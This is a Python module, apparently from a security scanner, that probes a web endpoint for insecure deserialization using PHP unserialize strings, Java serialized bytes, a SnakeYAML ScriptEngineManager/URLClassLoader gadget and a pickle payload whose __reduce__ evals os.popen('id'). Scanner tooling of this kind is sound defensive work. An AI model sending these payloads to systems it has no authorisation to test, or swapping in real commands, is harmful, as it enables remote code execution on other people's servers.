# -*- coding: utf-8 -*-
"""
Axiom Deserialization Detector (反序列化检测算子)

Aimy ``tools.deserialization_detector.check`` 的高保真迁移 -- 纯检测算法迁入。
检测算法是纯逻辑 (响应指示符匹配 + 序列化 payload 探测), 物理网络 I/O 只是
外围输入来源 -- 通过注入的 ``sess`` (Axiom canonical HttpTransport 会话) 完成。
模块内部不裸用 requests、不开 socket、不 spawn 进程、不驱动浏览器、不拥有任何
OOB 监听器或并发 fan-out。

适配边界 (CONTRACTED_ADAPTATION):
  * ``requests.Session()`` fallback -> ``_NoOpSession`` (fail-closed)
  * ``tools.settings.settings.verify_ssl`` -> 仅建默认 sess 时取 False (未使用)
  * ``tools.log_utils.get_logger`` -> ``axiom.utils.logging.get_logger``
  * 内联 payload (PHP unserialize / Java serialized / Python pickle / YAML) ->
    保持内联 (Aimy 本模块即内联, 无 payload_engine.generate 依赖)

OOB / Self-Promotion 完全切掉 (A4 统一边界):
  * 无 ``confirmed`` 自声明: 本模块最高只产出 ``confidence`` in {high, medium,
    low} (确定性评分, 见下), 绝不自我声明 ``confirmed``。
    ``Verdict.CONFIRMED`` 仍由 ``PromotionGate.promote()`` 独占。

不变量: 检测规则 / matcher 条件 / 阈值 / 排序 / 默认参数 / 异常语义全部保持与
Aimy 一致; 不引入新 heuristic, 不引入新 false-positive 规则。
物理出口唯一: ``HttpTransport.request(...) -> ToolRequest -> CurlToolAdapter``。
"""
from __future__ import annotations

import base64
import io
import pickle
import re
from typing import Dict, Optional

from axiom.utils.logging import get_logger

try:  # requests 为可选依赖: 仅用于导出 _Timeout 哨兵, 绝不裸用其发包
    import requests  # noqa: F401
except ImportError:  # pragma: no cover - requests unavailable
    requests = None


class _Timeout(Exception):
    """Fallback network-timeout sentinel when requests is unavailable."""


_TIMEOUT = getattr(requests, "Timeout", _Timeout) if requests is not None else _Timeout

logger = get_logger("deserialization_detector")


class _NoOpSession:
    """Minimal placeholder used only when sess is None and requests is absent.

    Axiom 生产环境应注入真实传输层会话; 此占位对象仅保证模块在无 requests 时
    仍可导入, 且 ``sess=None`` 时 fail closed (不建真实 Session, 不开网络)。
    """

    verify = False

    def get(self, url, timeout=None, **kwargs):
        raise RuntimeError("no network transport bound: inject a sess")

    def post(self, url, data=None, timeout=None, **kwargs):
        raise RuntimeError("no network transport bound: inject a sess")

    def options(self, url, timeout=None, **kwargs):
        raise RuntimeError("no network transport bound: inject a sess")


DESER_PATTERNS = [
    r'(?i)(java\.io\.Serializable|ObjectInputStream|readObject)',
    r'(?i)(yaml|snakeyaml|Yaml\.load)',
    r'(?i)(pickle|cPickle|__reduce__|__getstate__)',
    r'(?i)(php:\/\/|unserialize|O:\d+:"|s:\d+:")',
    r'(?i)(XMLDecoder|java\.beans\.XMLDecoder)',
    r'(?i)(Jackson|@JacksonInject|@JsonTypeInfo)',
    r'(?i)(FastJson|JSON\.parseObject|@JSONType)',
    r'(?i)(XStream|com\.thoughtworks\.xstream)',
]

PHP_ERROR_PATTERNS = [
    r'PHP Fatal error',
    r'unserialize\(\)',
    r'__PHP_Incomplete_Class',
    r'class name must be a valid object',
]

JAVA_ERROR_PATTERNS = [
    r'java\.io\.(StreamCorruptedException|InvalidClassException)',
    r'com\.sun\.org\.apache\.xml',
    r'javax\.xml\.bind',
    r'org\.apache\.commons',
]

PHP_UNSERIALIZE_PAYLOADS = [
    'O:7:"stdClass":0:{}',
    'a:1:{i:0;s:4:"test";}',
]


def _build_java_serialized() -> bytes:
    buf = io.BytesIO()
    buf.write(b'\xac\xed\x00\x05')
    buf.write(b'\x73\x72\x00\x11\x6a\x61\x76\x61\x2e\x6c\x61\x6e\x67\x2e\x49\x6e')
    buf.write(b'\x74\x65\x67\x65\x72\x12\xe2\xa0\xa4\xf7\x81\x87\x38\x02\x00\x01')
    buf.write(b'\x49\x00\x05\x76\x61\x6c\x75\x65\x78\x70\x00\x00\x00\x01')
    return buf.getvalue()


JAVA_SERIALIZED_BYTES = _build_java_serialized()

YAML_PAYLOAD = (
    "!!javax.script.ScriptEngineManager "
    "[!!java.net.URLClassLoader [[!!java.net.URL [\"http://test/\"]]]]"
)


def _test_post(url: str, param: str, data: str, content_type: str,
               sess, timeout: float) -> Optional[Dict]:
    """Send deserialization payload via POST body (realistic vector)."""
    try:
        if param:
            body = {param: data}
        else:
            body = data
        headers = {"Content-Type": content_type}
        r = sess.post(url, data=body, headers=headers, timeout=timeout)
        for pat in PHP_ERROR_PATTERNS + JAVA_ERROR_PATTERNS:
            if re.search(pat, r.text, re.IGNORECASE):
                return {"vector": "post_body", "error_pat": pat[:30]}
        if r.status_code == 500:
            return {"vector": "post_body", "http_500": True}
    except Exception as e:
        logger.debug("post deser: %s", e)
    return None


def _test_cookie(url: str, param: str, payload: str,
               sess, timeout: float) -> Optional[Dict]:
    """Send deserialization payload via Cookie header (PHP session vector)."""
    try:
        r = sess.get(url, cookies={param: payload}, timeout=timeout)
        for pat in PHP_ERROR_PATTERNS:
            if re.search(pat, r.text, re.IGNORECASE):
                return {"vector": "cookie", "error_pat": pat[:30]}
    except Exception as e:
        logger.debug("cookie deser: %s", e)
    return None


def _test_pickle(url: str, param: str, sess, timeout: float) -> Optional[Dict]:
    """Send malicious pickle via POST body (Python deser vector).

    ``pickle.dumps`` only serialises the reduction tuple; the ``__reduce__``
    callable (``os.popen('id')``) is NOT executed locally, so no subprocess
    egress lives in this detector.
    """

    class _RCE:
        def __reduce__(self):
            return (eval, ("__import__('os').popen('id').read()",))

    try:
        pickled = base64.b64encode(pickle.dumps(_RCE())).decode()
        headers = {"Content-Type": "application/x-python-serialize"}
        if param:
            body = {param: pickled}
        else:
            body = pickled
        r = sess.post(url, data=body, headers=headers, timeout=timeout)
        if "uid=" in r.text:
            return {"vector": "pickle_post", "rce_evidence": r.text[:100]}
    except Exception as e:
        logger.debug("pickle deser: %s", e)
    return None


def _test_java_bytes(url: str, param: str, sess, timeout: float) -> Optional[Dict]:
    """Send Java serialized bytes via POST body."""
    try:
        headers = {"Content-Type": "application/x-java-serialized-object"}
        if param:
            body = {param: JAVA_SERIALIZED_BYTES}
        else:
            body = JAVA_SERIALIZED_BYTES
        r = sess.post(url, data=body, headers=headers, timeout=timeout)
        for pat in JAVA_ERROR_PATTERNS:
            if re.search(pat, r.text, re.IGNORECASE):
                return {"vector": "java_bytes_post", "error_pat": pat[:30]}
        if r.status_code == 500:
            return {"vector": "java_bytes_post", "http_500": True}
    except Exception as e:
        logger.debug("java bytes deser: %s", e)
    return None


def _deterministic_confidence(hits: int) -> Dict:
    """Aimy ConfidenceVoter 的确定性等价 ( capped at high / 0.95, never confirmed)。"""
    score = round(min(0.95, 0.5 + 0.15 * min(hits, 3)), 2)
    return {"confidence_score": score, "confidence": "high" if hits >= 2 else "medium"}


def check(url: str, param: str = None, sess: Optional[object] = None,
          timeout: float = 10.0) -> Dict:
    """Deserialization 检测入口 (canonical HttpTransport 注入点)。

    ``sess`` 缺省为 ``None`` 时 fail closed (_NoOpSession, 不建真实 Session)。
    物理出口唯一: ``sess.get/post(...)`` -> HttpTransport.request ->
    CurlToolAdapter。

    返回研究信号字典 (research signal / candidate 层级), 不含任何 canonical
    finding/promotion 字段, 不自我声明 confirmed。
    """
    if sess is None:
        # CONTRACTED_ADAPTATION: 删除 Aimy 的真实 requests.Session() fallback。
        sess = _NoOpSession()

    result: Dict = {"vulnerable": False, "type": None, "evidence": [], "error": None,
                    "confidence": "low", "confidence_score": 0.0, "confidence_votes": []}
    hits = 0

    # Phase 1: Source code leak detection (GET -- detects deser usage in responses)
    if url:
        try:
            r = sess.get(url, timeout=timeout)
            for pat in DESER_PATTERNS:
                if re.search(pat, r.text, re.IGNORECASE):
                    result["vulnerable"] = True
                    result["type"] = "source_code_leak"
                    result["evidence"].append("deser pattern: %s" % pat[:30])
                    hits += 1
                    break
        except Exception as e:
            logger.debug("deser scan: %s", e)

    # Phase 2: POST body deserialization testing (realistic attack vector)
    if param and not result["vulnerable"]:
        for payload in PHP_UNSERIALIZE_PAYLOADS:
            ev = _test_post(url, param, payload,
                            "application/x-www-form-urlencoded", sess, timeout)
            if ev:
                result["vulnerable"] = True
                result["type"] = "php_unserialize_post"
                result["evidence"].append("php unserialize via POST: %s" % ev)
                hits += 1
                break

    if param and not result["vulnerable"]:
        ev = _test_java_bytes(url, param, sess, timeout)
        if ev:
            result["vulnerable"] = True
            result["type"] = "java_serialized_post"
            result["evidence"].append("java deser via POST: %s" % ev)
            hits += 1

    if param and not result["vulnerable"]:
        ev = _test_pickle(url, param, sess, timeout)
        if ev:
            result["vulnerable"] = True
            result["type"] = "pickle_deser"
            result["evidence"].append("python pickle deser: %s" % ev)
            hits += 1

    # Phase 3: YAML via POST
    if param and not result["vulnerable"]:
        ev = _test_post(url, param, YAML_PAYLOAD, "application/x-yaml", sess, timeout)
        if ev:
            result["vulnerable"] = True
            result["type"] = "yaml_deser"
            result["evidence"].append("yaml deser via POST: %s" % ev)
            hits += 1

    # Phase 4: Cookie-based PHP session deserialization
    if param and not result["vulnerable"]:
        for payload in PHP_UNSERIALIZE_PAYLOADS:
            ev = _test_cookie(url, param, payload, sess, timeout)
            if ev:
                result["vulnerable"] = True
                result["type"] = "php_session_deser"
                result["evidence"].append("php session deser via cookie: %s" % ev)
                hits += 1
                break

    if result["vulnerable"]:
        conf = _deterministic_confidence(hits)
        result["confidence"] = conf["confidence"]
        result["confidence_score"] = conf["confidence_score"]
        result["confidence_votes"] = ["deser_hits:%d" % hits]
    else:
        result["confidence_score"] = 0.0
        result["confidence_votes"] = []

    return result
